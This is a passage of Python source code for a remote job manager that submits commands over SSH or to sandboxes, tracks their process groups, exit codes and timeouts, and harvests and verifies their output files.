            if self._sandboxes.get(pid) == sandbox_id:
                del self._sandboxes[pid]
                self._sandbox_deadlines.pop(pid, None)

    # --- ssh --------------------------------------------------------------
    def _submit_ssh(self, alias: str, kw: dict) -> dict:
        if kw.get("inputs"):
            raise ComputeError(
                "staged inputs are not supported by the ssh transport; upload "
                "them explicitly before submit rather than running without them",
                "invalid_request",
            )
        # Parsed before the claim and admission (see _submit_byoc).
        timeout_s = int(kw.get("timeout_seconds") or 0)
        job_id = self._claim(
            f"ssh:{alias}", kw.get("idempotency_key"), kw.get("outputs")
        )
        admitted = self._resource_enabled(kw)
        if admitted:
            self._admit_resource(job_id, kw)
        workdir = _ssh_job_dir(job_id)
        own = _ssh_own_dir(workdir)
        script = kw["command"]
        # The job body runs under a wrapper whose only added responsibility is
        # to record the terminal exit code. Without an rc on disk a finished
        # job is indistinguishable from a killed one, and _result_ssh has no
        # honest state to report — so this write is what makes a *failed* ssh
        # job observable at all. It lands via rc.tmp + mv so a reader never
        # sees a half-written code (mv is atomic within one filesystem).
        # A deadline the job actually carries. `timeout_seconds` was accepted
        # and then never read, so an ssh job ran until the host reclaimed it.
        # `timeout` is asked for by name rather than assumed: a host without it
        # would otherwise silently run an unbounded job while the caller
        # believes a limit is in force.
        # `.` reads the whole script before it starts. `bash run.sh` reads it bit by bit,
        # and a command that brings the files of an earlier job, with the run.sh of that
        # one, went on in the middle of the other's text.
        body = "bash -c '. ./run.sh' ./run.sh"
        marker = ""
        if timeout_s > 0:
            # -k gives the job a grace period to flush before SIGKILL.
            # `gtimeout` is the same binary under the name Homebrew's coreutils
            # installs, so a macOS host is not silently denied a deadline.
            # `timeout` leads a process group of its own, so the command is not
            # in the group recorded below. The number of that group is the pid of
            # `timeout`, which `exec` lets us write down before it starts. A stop
            # needs it once the wrapper is gone (see `_ssh_cancel_script`).
            body = (
                "_o4s_to=$(command -v timeout || command -v gtimeout); "
                """sh -c 'printf " %s" "$$" 2>/dev/null >> "$0"; exec "$@"' """
                f'"$_o4s_own/pgid" "$_o4s_to" -k 10 -s TERM {timeout_s} {body}'
            )
            # The deadline writes its OWN marker, and the host reads that
            # marker rather than sniffing the exit code. `timeout` reports
            # expiry as 124, but 124 is also just a number a command may exit
            # with — and with no deadline armed at all, a plain `exit 124` was
            # being reported to the user as `timed_out`, sending them to look
            # for a walltime that was never set. The wall-clock test is what
            # separates "the deadline fired" from "the command happened to
            # return the same code": only a run that reached its budget can
            # have been ended by it. (A command that exits 124 in the final
            # second of its own budget remains indistinguishable; that is
            # inherent, and is the same contract the byoc wrapper documents.)
            marker = (
                f'if {{ [ "$rc" -eq {_TIMEOUT_EXIT_CODE} ] || [ "$rc" -eq 137 ]; }} '
                f'&& [ "$_o4s_wall" -ge {max(timeout_s - 1, 0)} ]; '
                f'then : > .timeout; : > "$_o4s_own/timeout"; fi; '
            )
        # The job records its own identity before it does anything else.
        # `$!` is a pid, and in the non-interactive login shell that `ssh host
        # cmd` actually gets — dash, ash, or bash without job control — it is
        # NOT the process group id: `set -m` does not enable job control there,
        # so the background job simply inherits the login shell's group.
        # Cancellation signalled `-$!`, found no such group, and on several
        # shells still exited 0 — reporting a freed allocation over a command
        # tree that kept running. Reading the real pgid back off the host is
        # the only thing that makes the group we signal verifiable.
        inner = (
            # Every process list shows it, so nobody takes this for another job's.
            f"{_SSH_WRAPPER_MARK}{job_id}; "
            f"{_SSH_WRAPPER_MARK}$(ps -o pgid= -p $$ 2>/dev/null | tr -d ' \\t\\n'); "
            f"_o4s_own={own}; {_ssh_boot('_o4s_boot')}"
            # The machine, before anybody can learn that the job is there. In a
            # subshell, because bash 3.2 puts what it could not write, on a full disk,
            # into its next output.
            '(echo "${_o4s_boot:--} $(uname -n)" > "$_o4s_own/machine"); '
            # 0 for a group nobody could read: the deadline's comes third.
            'printf "%s %s" "$$" "${_o4s_pg:-0}" > "$_o4s_own/pgid.tmp"; '
            'mv -f "$_o4s_own/pgid.tmp" "$_o4s_own/pgid"; '
            # Nothing starts that a stop could not find.
            '[ -s "$_o4s_own/pgid" ] || exit; '
            # A stop came first: see `_SSH_LATE`.
            '[ ! -e "$_o4s_own/stopped" ] || '
            '{ echo "not started" > "$_o4s_own/stopped"; exit; }; '
            # Wherever a process of the job goes, this goes with it. A stop tells
            # them by it from those of others that have the job's numbers today.
            'export _o4s_job="$PWD"; '
            "_o4s_t0=$(date +%s); "
            f"{body} > stdout.log 2> stderr.log; rc=$?; "
            "_o4s_wall=$(( $(date +%s) - _o4s_t0 )); "
            # Here 1.0.4 and earlier look for them, if somebody goes back to one. The
            # command may have put some here, with the directory of another job.
            "rm -f .rc .timeout; "
            f"{marker}"
            'printf "%s" "$rc" > .rc.tmp; mv -f .rc.tmp .rc; '
            # rc last: a reader that sees an exit code can trust every marker
            # beside it is already settled.
            'printf "%s" "$rc" > "$_o4s_own/rc.tmp"; '
            'mv -f "$_o4s_own/rc.tmp" "$_o4s_own/rc"'
        )
        # setsid puts the job in a session of its own, so the group we signal
        # contains the job and nothing else. It is absent on stock macOS, which
        # is why it is probed rather than required — the read-back above is
        # what makes cancellation correct either way.
        #
        # The braces are load-bearing. `&` binds looser than `&&`, so
        # `mkdir && cd && cat > run.sh && nohup ... & echo $!` makes the WHOLE
        # and-list asynchronous — and POSIX assigns an async list's stdin to
        # /dev/null. `cat` then read nothing, run.sh was written empty, and
        # `bash run.sh` exited 0 without ever running the job. Grouping keeps
        # `&` scoped to the nohup alone, so `cat` stays in the foreground and
        # actually receives the script over the ssh channel.
        # Checked before anything is written, so a host without it fails the
        # submit loudly instead of running an unbounded job while the caller
        # believes a limit is in force.
        guard = (
            "{ command -v timeout >/dev/null 2>&1 || "
            "command -v gtimeout >/dev/null 2>&1; } || "
            "{ echo 'openai4s: neither timeout(1) nor gtimeout(1) is on this "
            "host, so timeout_seconds cannot be honoured' >&2; exit 127; } && "
            if timeout_s > 0
            else ""
        )
        launch = (
            "_o4s_ss=; command -v setsid >/dev/null 2>&1 && _o4s_ss=setsid; "
            f"nohup $_o4s_ss bash -c {shlex.quote(inner)} >/dev/null 2>&1 & "
            "_o4s_bg=$!; _o4s_n=0; "
            f'while [ ! -e {own}/pgid ] && [ "$_o4s_n" -lt 10 ]; do '
            "sleep 1; _o4s_n=$(( _o4s_n + 1 )); done; "
            # Empty, it is all that the wrapper could do. It has ended then. Without it,
            # the wrapper is late, or could make no file, or there is no bash to run it.
            # `stopped` keeps one from starting that is late and only seems to have ended.
            # If the directory is gone, or has an exit code in it, the job has run: it
            # has deleted the rest. The code is there before the wrapper ends.
            f"if [ -d {own} ] && [ ! -s {own}/pgid ] && {{ [ -e {own}/pgid ] || "
            f'! kill -0 "$_o4s_bg" 2>/dev/null; }} && [ ! -e {own}/rc ]; then '
            f"touch {own}/stopped 2>/dev/null || :; [ -s {own}/pgid ] || {{ "
            "echo 'openai4s: this host could not write down the numbers of the job "
            "(its disk may be full, or it has no bash), so the job was not started' "
            ">&2; exit 1; }; fi; "
            f"set -- $(cat {own}/pgid 2>/dev/null); "
            # On a line of its own, whatever the host printed before it.
            f'printf "\\n{_SSH_SUBMIT_TAG} %s %s\\n" "${{1:-$_o4s_bg}}" "${{2:-}}"'
        )
        body_bytes = script.encode("utf-8")
        remote = (
            f"echo; echo {_SSH_SUBMIT_READY}; "
            f"mkdir -p {workdir} {own} && cd {workdir} && "
            f"{guard}"
            f"cat > run.sh && "
            # What the connection carried until it broke is not the job.
            f'[ "$(wc -c < run.sh)" -eq {len(body_bytes)} ] && '
            f"{{ {launch}; }}"
        )
        # Whether the host may have the job, and how the connection ended. ssh ends
        # with 255 if it broke, and no step of the script does.
        sent, code, said = True, 255, b""
        try:
            proc = _run_capped(
                self._ssh_argv(alias, remote),
                input=body_bytes,
                # On a line of its own: a forced command may print the whole script.
                input_after=f"\n{_SSH_SUBMIT_READY}\n".encode(),
                timeout=60,
            )
            sent, code, said = proc.input_sent, proc.returncode, proc.stdout
            failure = proc.stderr.decode("utf-8", "replace").strip()
            what = "the connection was lost during the submit"
        except subprocess.TimeoutExpired as e:
            sent, said = getattr(e, "input_sent", True), e.output or b""
            failure = _no_ssh_answer(e)
            what = f"the submit got {failure}"
        except OSError as e:
            sent, failure = False, f"ssh could not be run: {e}"
        text = said.decode("utf-8", "replace")
        if code != 0:
            # A line that broke off could name some other process.
            text = text[: text.rfind("\n") + 1]
        # Whatever came after it, an acknowledgement says that the job is there.
        pid, pgid = _parse_ssh_submit_ack(text)
        if not pid and sent and (code == 255 or code < 0):
            # We do not know whether the host started it. The claim row stays
            # at `staging` with the workdir recorded, which is what makes this
            # reconcilable instead of an orphan.
            unanswered = f"{_SUBMIT_UNANSWERED}{what}"
            self._persist(
                job_id,
                status=states.UNKNOWN,
                workdir=workdir,
                reason=unanswered,
                termination_reason=states.REASON_SUBMIT_INDETERMINATE,
            )
            self._track_live(
                job_id,
                f"ssh:{alias}",
                states.UNKNOWN,
                alias=alias,
                workdir=workdir,
                termination_reason=states.REASON_SUBMIT_INDETERMINATE,
                reason=unanswered,
            )
            self._event(job_id, "submit_indeterminate", {"error": what})
            raise ComputeError(
                f"ssh submit failed: {failure or what}; job {job_id} may be running "
                f"on {alias} in {workdir}, so poll or cancel it before you submit it "
                f"again",
                "unknown_state",
                indeterminate=True,
            )
        if not pid and not (sent and code == 0):
            if sent:
                refusal = "ssh submit rejected"
                failure = failure or "ssh submit failed"
            elif 0 <= code < 255:
                refusal = _NOT_RUN
                failure = (
                    f"ssh submit failed: {failure or 'no usable answer'}; {refusal}"
                )
            else:
                refusal = f"{_NOT_SENT}ssh {alias} echo ok"
                failure = (
                    f"ssh submit failed: {failure or 'no usable answer'}; {alias} did "
                    f"not get the job, so nothing was started"
                )
            landed = self._persist_terminal(
                job_id,
                status=states.FAILED,
                reason=refusal,
                workdir=workdir,
                termination_reason=states.REASON_SUBMIT_REJECTED,
                terminal_at=_now_ms(),
            )
            if landed:
                if admitted:
                    self._release_resource(job_id)
                self._event(job_id, "submit_rejected", {"rc": code, "sent": sent})
            else:
                self._persist(
                    job_id,
                    status=states.UNKNOWN,
                    reason="ssh submit rejection could not be recorded",
                    workdir=workdir,
                    termination_reason=states.REASON_SUBMIT_INDETERMINATE,
                )
                self._track_live(
                    job_id,
                    f"ssh:{alias}",
                    states.UNKNOWN,
                    alias=alias,
                    workdir=workdir,
                    termination_reason=states.REASON_SUBMIT_INDETERMINATE,
                    reason="ssh submit rejection could not be recorded",
                )
                raise ComputeError(
                    "ssh submit rejection could not be recorded",
                    "unknown_state",
                    indeterminate=True,
                )
            raise ComputeError(failure, "transient", indeterminate=False)
        if not pid:
            # The shell exited 0 but said nothing we can identify the job by.
            # Anything may be running out there under a pid we never learned.
            self._persist(
                job_id,
                status=states.UNKNOWN,
                workdir=workdir,
                reason="ssh submit produced no job acknowledgement",
                termination_reason=states.REASON_SUBMIT_INDETERMINATE,
            )
            self._track_live(
                job_id,
                f"ssh:{alias}",
                states.UNKNOWN,
                alias=alias,
                workdir=workdir,
                termination_reason=states.REASON_SUBMIT_INDETERMINATE,
                reason="ssh submit produced no job acknowledgement",
            )
            self._event(job_id, "submit_indeterminate", {"stdout": text[:200]})
            raise ComputeError(
                f"ssh submit to {alias} exited 0 without acknowledging a job "
                f"id; something may be running in {workdir}",
                "unknown_state",
                indeterminate=True,
            )
        # The remote pid is the provider's receipt: evidence the job exists out
        # there, independent of anything this process chose to believe. Persist
        # it to the ledger BEFORE memory believes the job is cleanly running,
        # and do not swallow a dropped write — a running ssh job reported as
        # clean `running` over a `staging` row with no pid is unrecoverable
        # after a restart, the same orphan class the byoc arm just closed.
        if admitted and not self._bind_and_start_resource(job_id, pid):
            return self._degrade_submit_to_indeterminate(
                job_id,
                provider=f"ssh:{alias}",
                alias=alias,
                workdir=workdir,
                pid=pid,
                pgid=pgid,
                reason="submit succeeded but resource admission could not be started",
                extra_return={"remote_workdir": workdir},
            )
        landed = self._persist_receipt(
            job_id,
            status=states.RUNNING,
            alias=alias,
            workdir=workdir,
            pid=pid,
            pgid=pgid,
            receipt=pid,
            submitted_at=_now_ms(),
        )
        if not landed:
            return self._degrade_submit_to_indeterminate(
                job_id,
                provider=f"ssh:{alias}",
                alias=alias,
                workdir=workdir,
                pid=pid,
                pgid=pgid,
                reason="submit succeeded but the receipt could not be persisted",
                extra_return={"remote_workdir": workdir},
            )
        with self._lock:
            self._jobs[job_id] = {
                "job_id": job_id,
                "provider": f"ssh:{alias}",
                "alias": alias,
                "workdir": workdir,
                "status": "running",
                "pid": pid,
                "pgid": pgid,
                "outputs": kw.get("outputs"),
            }
        self._event(job_id, "submitted", {"pid": pid, "pgid": pgid, "workdir": workdir})
        return {
            "job_id": job_id,
            "status": "running",
            "remote_workdir": workdir,
            "concurrency": {"live": self._live_count(), "limit": self._limit},
        }

    # --- result / harvest -------------------------------------------------
    def result(self, kw: dict) -> dict:
        job_id = kw["job_id"]
        with self._lock:
            job = self._jobs.get(job_id)
        if job is None:
            raise ComputeError(f"no such job {job_id!r}", "not_found")
        lock = _collect_lock(job_id)
        if not lock.acquire(timeout=self._HELPER_TIMEOUT_S):
            # Whoever has it may be done with the job, and busy with its files.
            ssh = self._split(job["provider"])[0] == "ssh"
            recorded = self._stored_terminal_result(job, left_on_remote=ssh)
            return self._with_job_facts(
                job,
                recorded
                or {
                    "status": "unknown",
                    "exit_code": None,
                    "error_kind": "harvest_pending",
                    "reason": "another request is still collecting this job",
                    "hint": "call .result() again later",
                },
            )
        try:
            result = self._collect(job)
        finally:
            lock.release()
        return self._with_job_facts(job, result)

    def _collect(self, job: dict) -> dict:
        """Probe one job and, if it is over, collect it. Under its lock."""
        held = getattr(_HOLDING, "locks", None)
        if held is not None:
            # Once more, so that it is not free yet when our caller gives it back.
            lock = _collect_lock(job["job_id"])
            lock.acquire()
            held.append(lock)
        if self._split(job["provider"])[0] == "ssh":
            return self._result_ssh(job)
        return self._result_byoc(job)

    @staticmethod
    def _with_job_facts(job: dict, result: dict) -> dict:
        enriched = dict(result)
        enriched.setdefault("job_id", job["job_id"])
        enriched.setdefault("provider", job.get("provider"))
        enriched.setdefault(
            "receipt", job.get("receipt") or job.get("sandbox_id") or job.get("pid")
        )
        enriched.setdefault(
            "remote_environment",
            job.get("alias") or job.get("provider"),
        )
        enriched.setdefault("input_versions", list(job.get("input_versions") or []))
        return enriched

    def _result_byoc(self, job: dict) -> dict:
        # Before the provider is dispatched at all, exactly as the ssh path
        # does. A byoc sandbox is *warm and reused*: once job A is over on
        # record, submitting job B clears A's directory away, so there is
        # nothing left to ask about, and what is on record is all there is.
        # `wait` is also not free — it blocks on the provider for a job that
        # already ended.
        cached = self._stored_terminal_result(job, left_on_remote=False)
        if cached is not None:
            return cached
        withheld = self._without_results(job)
        if withheld is not None:
            return withheld
        pid = job["provider"].split(":", 1)[1]
        prov = self._byoc(pid)
        creds = self._provider_creds(prov)
        place = self._place(job)
        try:
            # Before the question: the answer is not about one that gets in there later.
            # Nor is it about one that names no sandbox yet, which may go to another.
            on_record = self._on_record_in(pid, job["sandbox_id"])
            beside = [row for row in on_record if row["sandbox_id"]]
        except Exception:  # noqa: BLE001 - only what is noted on them depends on it
            beside = []
        before = [dict(self._recorded(job)), *beside]
        with _exchange_dir() as stage:
            try:
                rep = self._run_helper(
                    prov, "wait", {**place, "poll_seconds": 5}, creds, stage
                )
            except ComputeError as error:
                if error.error_kind != "not_found":
                    raise
                rep = {"gone": "unknown"}
            gone = rep.get("gone") or ("stopped" if place["was_stopped"] else "")
            if rep.get("ready") or gone not in _OUT_OF_REACH:
                self._heard_from(before)
            if not rep.get("ready"):
                over = self._without_a_job(job, gone, beside) if gone else None
                note = str(self._recorded(job).get("reason") or "")
                if not gone and note.startswith((_HELD_BACK, _ANOTHER_REQUEST)):
                    self._note_live(job, self._submit_error(job))
                return over or {
                    "status": "running",
                    "job_id": job["job_id"],
                    "hint": "job still running — call .result() again later",
                }
            exit_code = rep.get("job_exit_code")
            phase_err = rep.get("phase_read_error")
            if exit_code is None:
                # The helper reached a ready state but could not read a
                # terminal exit code out of .phase. Previously this fell
                # through to "done" because None is falsy — the single worst
                # false-success in this module.
                #
                # Not cached onto the job, for the same reason as the ssh path:
                # `unknown` is unresolved, not terminal, so a later poll must
                # stay free to resolve it. It also keeps the job inside
                # _live_count() — a job we cannot account for is conservatively
                # still occupying its slot, rather than freeing capacity we
                # have no evidence is free. What the row gets is a note.
                self._note_live(job, _NO_CODE_IN_SANDBOX)
                return {
                    "status": "unknown",
                    "job_id": job["job_id"],
                    "exit_code": None,
                    "error_kind": "unknown_state",
                    "reason": phase_err
                    or "provider reported the job ready without a terminal exit code",
                    "stdout_tail": rep.get("stdout_tail", ""),
                    "stderr_tail": rep.get("stderr_tail", ""),
                    "left_on_remote": False,
                    "hint": (
                        "the job's outcome could not be established; treat any "
                        "harvested output as unverified"
                    ),
                }
            harvested: Path | None = None
            try:
                entries, harvested = self._harvest(job["job_id"], stage)
                harvest_error = None
            except UnsafeArchiveError as e:
                entries = []
                harvest_error = str(e)

        # `entries` was built from the host-owned staging dir, so reconcile is
        # immune to a planted file. Only now is the verified tree published into
        # the workspace copy that `save_artifact` can reach.
        #
        # The `finally` is the ssh path's discipline applied here. A successful
        # publish renames the staging tree into `dest`, so the removal is a
        # no-op; a `_safe_harvest_dest` rejection or a publish failure would
        # otherwise strand the whole harvested tree under the data dir, one per
        # poll. (`_harvest` cleans up its own allocation when it raises before
        # returning, which is the other half of the same leak.)
        try:
            dest = self._safe_harvest_dest(job["job_id"])
            if harvested is not None:
                self._publish_harvest(harvested, dest)
        finally:
            if harvested is not None:
                shutil.rmtree(harvested, ignore_errors=True)
        out_files = [str(dest / item["path"]) for item in entries]
        featured, missing = manifest.reconcile(entries, job.get("outputs"))
        featured_files = [str(dest / rel) for rel in featured]

        # Exited 0 but nothing verifiable came back. Calling that a success is
        # the single worst outcome available here, so it is a failure with the
        # cause recorded rather than a status of its own. `phase_err` is the
        # wrapper's own tar/mv losing the outputs; `missing` is the job simply
        # not producing what it promised, which nothing checked before; and
        # `unverified_files` is a file that arrived but could not be read, so
        # there is no content hash standing behind it.
        unverified_files = manifest.unverified(entries)
        unverified = bool(phase_err or harvest_error or missing or unverified_files)
        notes = []
        if missing:
            notes.append(f"declared outputs never arrived: {', '.join(missing)}")
        if unverified_files:
            notes.append(
                f"harvested but unreadable, so unverifiable: "
                f"{', '.join(unverified_files)}"
            )
        status, reason, termination = _with_time_limit(
            _time_limit(rep),
            states.SUCCEEDED if exit_code == 0 and not unverified else states.FAILED,
            _why_unverified(phase_err or harvest_error, notes),
            states.REASON_OUTPUTS_UNVERIFIED if unverified else None,
        )
        conflict = self._commit_terminal(
            job,
            status,
            event=status,
            event_payload={"exit_code": exit_code},
            exit_code=exit_code,
            terminal_at=_now_ms(),
            reason=reason,
            termination_reason=termination,
            artifact_manifest=entries,
            integrity_sha256=manifest.manifest_digest(entries),
        )
        if conflict is not None:
            return self._terminal_conflict_result(
                job, status, conflict, out_files, entries
            )
        job["exit_code"] = exit_code
        result = {
            "status": status,
            "exit_code": exit_code,
            "output_files": out_files,
            "featured_files": featured_files,
            "artifact_manifest": entries,
            "integrity_sha256": manifest.manifest_digest(entries),
            "stdout_tail": rep.get("stdout_tail", ""),
            "stderr_tail": rep.get("stderr_tail", ""),
            "job_wall_s": rep.get("job_wall_s"),
            "left_on_remote": False,
        }
        # As `_stored_terminal_result` has it from the next poll on.
        if reason:
            result["reason"] = reason
        if status == states.TIMED_OUT and termination:
            result["termination_reason"] = termination
        self._say_where_it_is(result, job | {"termination_reason": termination})
        if phase_err:
            result["phase_read_error"] = phase_err
        if harvest_error:
            result["harvest_error"] = harvest_error
            result["error_kind"] = "unsafe_archive"
        if missing:
            result["unharvested_outputs"] = missing
        if unverified_files:
            result["unverified_files"] = unverified_files
        stay_remote = manifest.remote_patterns(job.get("outputs"))
        if stay_remote:
            # Stated rather than silently ignored. The provider wrapper tars
            # the whole `out/` tree from inside the sandbox, so this transport
            # cannot keep a declared file behind — and a caller who asked for
            # that has to hear it did not happen, not discover it later from a
            # file listing.
            result["residency_unenforced"] = {
                "patterns": stay_remote,
                "note": (
                    "residency: remote is enforced on the ssh transport; this "
                    "provider archives the whole out/ directory in-sandbox, so "
                    "these files were harvested anyway"
                ),
            }
        return result

    def _place(self, job: dict) -> dict:
        """Where the helper is to look for a sandbox job, and what it cannot see there.

        A record from before has no directory. The helper takes that for ``/work``
        itself, where all jobs worked. The request says so all the same: by that the
        helper knows a host that reads ``gone`` in the reply.

        Once somebody has started a sandbox again, nothing in it shows that it had been
        stopped, and that none of its jobs can be at work any more. The record does.
        """
        return {
            "sandbox_id": job["sandbox_id"],
            "workdir": job.get("workdir"),
            "was_stopped": bool(self._told(job, "sandbox_stopped")),
        }

    def _ask_sandbox(
        self, pid: str, op: str, req: dict, timeout_s: float | None = None
    ) -> dict:
        """Run one operation in a sandbox, or on it. Raises :class:`_OutOfReach` if the
        provider does not know it."""
        prov = self._byoc(pid)
        creds = self._provider_creds(prov)
        with _exchange_dir() as stage:
            try:
                return self._run_helper(prov, op, req, creds, stage, timeout=timeout_s)
            except ComputeError as error:
                if error.error_kind != "not_found":
                    raise
                raise _OutOfReach(
                    "unknown",
                    f"the provider does not know sandbox {req['sandbox_id']!r}: either "
                    f"it was removed, or it was created with other credentials or on "
                    f"another Docker than the provider uses now, and then it may still "
                    f"be running and billing",
                ) from error

    def _without_results(self, job: dict) -> dict | None:
        """What a poll answers when there is no use in asking the provider, or None.

        Either no sandbox is on record for the job, or it is one from before that
        shared a directory, and what lies there may be another one's (:meth:`_doubt`).
        A job whose results a later one has cleared ends here. Nobody can ever read
        them, and left live it would hold its slot for good.
        """
        if not job.get("sandbox_id"):
            # This manager may have been built before the submit was through.
            job["sandbox_id"] = self._recorded(job).get("sandbox_id")
        if not job["sandbox_id"]:
            return {
                "status": states.UNKNOWN,
                "job_id": job["job_id"],
                "exit_code": None,
                "error_kind": "unknown_state",
                "reason": (
                    "no sandbox is on record for this job: it is still being sent, "
                    "or its submit was never answered"
                ),
                "hint": (
                    "it may be running and billing; if this does not change, look "
                    "for it at the provider"
                ),
            }
        doubt = self._doubt(job)
        if doubt is None:
            return None
        why, other = doubt
        if why == "cleared":
            return self._end_without_code(job, _CLEARED_BY + other, cleared_by=other)
        noted = self._recorded(job)
        if noted["status"] != states.UNKNOWN and not self._out_of_reach(noted):
            # The page shows the record. After a submit without an answer that says
            # `unknown` already, and why. And that nobody can ask its sandbox is what the
            # next cancel has to find there.
            self._note_live(job, _WHOSE_RESULTS)
        return {
            "status": states.UNKNOWN,
            "job_id": job["job_id"],
            "exit_code": None,
            "error_kind": "unknown_state",
            "reason": _WHOSE_RESULTS,
            "left_on_remote": False,
            "hint": (
                "it holds its slot until you cancel it, which ends the other jobs in "
                "that sandbox too"
            ),
        }

    def _without_a_job(self, job: dict, gone: str, beside: list[dict]) -> dict | None:
        """What a poll answers when the helper found that no exit code will ever come.

        ``gone`` is what it missed: the ``processes`` of the job, its ``directory``, the
        ``sandbox``, or the ``launch``, which then never happens either. The job ends here,
        with what is known about it. Left live it would hold its slot until somebody
        cancels it, and that ends the jobs beside it.

        One stays open, and is not said to run: nothing of it has started, and no other
        job has got into the sandbox that was made for it. That bills, and on the page
        nothing but a stop of this job destroys it.

        So does one that is :data:`_OUT_OF_REACH`: an exit code may be there after all.
        Those ``beside`` it are too, and their records say so as well. Once the sandbox
        runs again, only that shows that it had been stopped.

        None if this is not for a poll to say.
        """
        pid, sandbox_id = job["provider"].split(":", 1)[1], job["sandbox_id"]
        if self._stops_at(pid, sandbox_id):
            return None
        # In this order: a stop has noted the end of the sandbox before it leaves.
        if self._is_destroyed(pid, sandbox_id):
            if states.is_terminal(job.get("status")):
                # Known to this manager alone: the row could not be written when the job
                # was submitted. Another cancel would only say again that it is over.
                return {
                    "status": job["status"],
                    "job_id": job["job_id"],
                    "exit_code": job.get("exit_code"),
                    "reason": job.get("reason") or "",
                    "left_on_remote": False,
                }
            self._note_live(job, _NOT_WRITTEN_DOWN)
            return {
                "status": states.UNKNOWN,
                "job_id": job["job_id"],
                "exit_code": None,
                "error_kind": "unknown_state",
                "reason": _NOT_WRITTEN_DOWN,
                "left_on_remote": False,
                "hint": "call .result() again; if it says the same, cancel the job once more",
            }
        if gone in _OUT_OF_REACH:
            note = _OUT_OF_REACH[gone] + sandbox_id
            for each in (job, *beside):
                self._note_live(each, note)
            if gone == "stopped":
                way_out = "start its sandbox again, then call .result() once more"
            else:
                way_out = (
                    "go back to the credentials, or the Docker, that its sandbox was "
                    "created with, then call .result() once more; if the sandbox was "
                    "removed, cancel the job to end it on record"
                )
            return {
                "status": states.UNKNOWN,
                "job_id": job["job_id"],
                "exit_code": None,
                "error_kind": "unknown_state",
                "reason": note,
                "left_on_remote": False,
                "hint": way_out,
            }
        started = self._got_in(self._recorded(job))
        if gone == "launch" and started:
            # Then the job itself has deleted what the launch left, and may be at work.
            return None
        reason = self._submit_error(job)
        if gone in ("launch", "directory") and not started:
            if not any(map(self._got_in, self._on_record_in(pid, sandbox_id))):
                usable = self._sandboxes.get(pid) == sandbox_id
                if usable and self._time_for_jobs(pid) >= MIN_RUN_S:
                    way_out = ", or submit the job again, which uses it"
                else:
                    way_out = ""
                return {
                    "status": states.UNKNOWN,
                    "job_id": job["job_id"],
                    "exit_code": None,
                    "error_kind": "unknown_state",
                    "reason": reason,
                    "left_on_remote": False,
                    "hint": (
                        f"nothing of it is running, but its sandbox may still be "
                        f"billing; a cancel destroys that{way_out}"
                    ),
                }
        if gone == "processes":
            reason = _NOTHING_LEFT[gone] + (job.get("workdir") or _sandbox_root())
        return self._end_without_code(
            job,
            reason or _NOTHING_LEFT.get(gone, ""),
            (
                states.REASON_SUBMIT_REJECTED
                if gone == "launch"
                else states.REASON_NO_EXIT_CODE
            ),
            gone=gone,
        )

    def _heard_from(self, rows: list[dict]) -> None:
        """Take back that nobody can ask about the jobs in a sandbox: it has answered.

        ``rows`` is what was on record before it was asked, of all of them. What another
        request has found out since then is newer than the answer. A job that waits for
        its files goes on waiting for them.
        """
        for row in rows:
            reason = row.get("reason")
            if self._out_of_reach(row) and self._recorded(row).get("reason") == reason:
                if self._files_pending(row):
                    note = _HARVEST_PENDING + self._why_no_files(row)
                else:
                    note = self._submit_error(row)
                self._note_live(row, note)

    def _on_record_in(self, pid: str, sandbox_id: str) -> list[dict]:
        """The records of all jobs that were sent to a sandbox, over or not."""
        if self._store is None:
            return []
        return self._store.compute_jobs_in_sandbox(
            self._owner_key, f"byoc:{pid}", sandbox_id
        )

    def _stops_at(self, pid: str, sandbox_id: str) -> int:
        """How many stops are at work on a sandbox.

        If something is gone from there, that may be the doing of one of them, and then it
        is for that one to record what it has ended, and why. A submit, which is there as
        a path, does not count: in a sandbox that it destroys, every job that has started
        is over on record.
        """
        there = (self._install_id, pid, sandbox_id)
        with _AT_WORK_LOCK:
            at_work = [who for who, at in _AT_WORK.items() if at == there]
        return sum(not isinstance(who, Path) for who in at_work)

    def _end_without_code(
        self,
        job: dict,
        reason: str,
        termination: str = states.REASON_NO_EXIT_CODE,
        **because: Any,
    ) -> dict:
        """End a job of which nobody will ever read an exit code. Returns the answer.

        If somebody had read it, and only the files did not come, it ends with that.
        """
        status, exit_code = states.FAILED, None
        seen = self._seen_over(job)
        if seen is not None:
            exit_code = seen.exit_code
            status, reason, termination = self._without_files(job, seen, _FILES_GONE)
        conflict = self._commit_terminal(
            job,
            status,
            event=status,
            event_payload={"exit_code": exit_code, **because},
            exit_code=exit_code,
            terminal_at=_now_ms(),
            reason=reason,
            termination_reason=termination,
        )
        if conflict is not None:
            return self._terminal_conflict_result(job, status, conflict, [])
        result = {
            "status": status,
            "exit_code": exit_code,
            "output_files": [],
            "featured_files": [],
            "reason": reason,
            "left_on_remote": False,
            "hint": "submit it again if its results are still wanted",
        }
        self._say_where_it_is(result, job | {"termination_reason": termination})
        return result

    def _doubt(self, job: dict) -> tuple[str, str] | None:
        """Why the exit code and the files that a poll would find may not be the job's.

        None if they certainly are, as they are for every job that has a directory of
        its own. A job from before is on record without one. All of those worked in
        ``/work`` itself, and every submit wiped it, so what lies there belongs to the
        last one that got in. With the job that raises it, the doubt is one of these:

        * ``cleared``: a later job certainly got in;
        * ``unsure``: nobody knows whether a later job got in. Or whether this one
          did, and there was a job before it.

        Raises if the record cannot be read.
        """
        if job.get("workdir") or self._store is None:
            return None
        job_id, row = job["job_id"], self._recorded(job)
        there = self._store.compute_jobs_in_sandbox(
            self._owner_key, job["provider"], job["sandbox_id"]
        )
        before = {other["job_id"]: other for other in there if not other["workdir"]}
        order = list(before)
        later = order[order.index(job_id) + 1 :] if job_id in before else []
        doubt: tuple[str, str] | None = None
        for other_id, other in before.items():
            # If this one got in, its own submit wiped what was there before it.
            if other_id == job_id or (self._got_in(row) and other_id not in later):
                continue
            if other["termination_reason"] == states.REASON_SUBMIT_REJECTED:
                continue
            if other_id in later and self._got_in(other):
                return "cleared", other_id
            doubt = doubt or ("unsure", other_id)
        return doubt

    @staticmethod
    def _got_in(job: dict) -> bool:
        """Whether a sandbox job certainly got into its sandbox: the submit was
        answered, or an exit code has been read there since."""
        return bool(
            job.get("status") == states.RUNNING
            or job.get("submitted_at")
            or job.get("exit_code") is not None
        )

    def _harvest(self, job_id: str, stage: Path) -> tuple[list[dict], Path | None]:
        """Unpack the remote's out.tar.gz and record it.

        Returns ``(entries, harvested)``: the manifest — path, size and sha256
        per file — and the host-owned directory the bytes were extracted into,
        or ``None`` when there was nothing to harvest. The manifest is built
        from that host-owned directory, never the kernel-writable workspace, so
        a cell cannot plant a declared output and have it counted as produced.
